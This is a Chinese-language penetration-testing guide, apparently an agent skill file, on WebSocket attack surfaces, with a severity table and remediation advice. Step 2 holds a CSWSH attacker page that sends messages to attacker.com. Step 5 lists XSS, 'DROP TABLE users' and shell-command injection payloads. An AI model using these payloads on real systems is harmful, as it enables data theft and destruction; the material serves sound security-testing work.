---
name: websocket_attack_surface
description: WebSocket 安全测试，涵盖跨站 WebSocket 劫持、输入验证和认证绕过
---

# WebSocket 安全

WebSocket 维持持久的双向连接，通常不受应用于 HTTP 端点的相同安全控制约束，使其成为高价值的攻击面。

## 攻击面

**连接弱点**
- 缺少 `Origin` 头部验证 → 跨站 WebSocket 劫持（CSWSH）
- 握手中无认证令牌（依赖不带 `SameSite` 的 Cookie）
- 升级端点无需会话验证即可访问

**消息级问题**
- 未清理的消息作为命令或 SQL/操作系统调用处理
- JSON 消息注入（参数篡改、权限提升）
- 通过 WebSocket 消息反射到 DOM 导致 XSS
- 二进制协议操纵

## 测试方法

### 步骤 1 – 检查握手
```
GET /ws HTTP/1.1
Upgrade: websocket
Connection: Upgrade
Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==
Origin: https://target.com
```
在 Burp 中捕获；注意请求中的 Cookie 和任何认证令牌。

### 步骤 2 – 跨站 WebSocket 劫持（CSWSH）
创建攻击者页面：
```html
<script>
var ws = new WebSocket("wss://target.com/ws");
ws.onmessage = function(e) {
  fetch("https://attacker.com/log?d=" + btoa(e.data));
};
</script>
```
如果服务端接受使用会话 Cookie 的跨源连接，敏感数据将被窃取。

### 步骤 3 – 在 Burp 中更改 Origin 头部
拦截 WebSocket 升级请求并将 `Origin` 更改为 `https://attacker.com`。如果服务端仍然升级，则缺少来源验证。

### 步骤 4 – 消息注入/篡改
连接后，修改消息字段：
```json
{"action": "getUser", "userId": "1"}
→ {"action": "getUser", "userId": "2"}
```
查找 IDOR、权限提升或消息载荷中的注入。

### 步骤 5 – 通过消息进行注入
```json
{"message": "<img src=x onerror=alert(1)>"}
{"query": "'; DROP TABLE users; --"}
{"cmd": "ls /"}
```

### 步骤 6 – 认证绕过
尝试在不带 Cookie 或使用过期令牌的情况下连接到 `wss://target.com/ws`。检查服务端是否允许未认证的消息处理。

## 严重程度评估

| 条件 | 严重程度 |
|------|----------|
| CSWSH 泄露敏感用户数据 | 高 |
| WebSocket 端点上的认证绕过 | 高 |
| 通过消息进行命令/SQL 注入 | 严重 |
| 通过反射的 WebSocket 消息进行 XSS | 中-高 |
| 通过消息篡改进行 IDOR | 中 |

## 修复

- 在服务端对照显式白名单验证 `Origin` 头部
- 在 WebSocket 握手中要求显式认证令牌（不仅是会话 Cookie）
- 对 WebSocket 消息应用与 HTTP 端点相同的输入验证
- 使用 `SameSite=Strict` Cookie 防止 CSWSH
- 实现每连接速率限制和消息大小限制
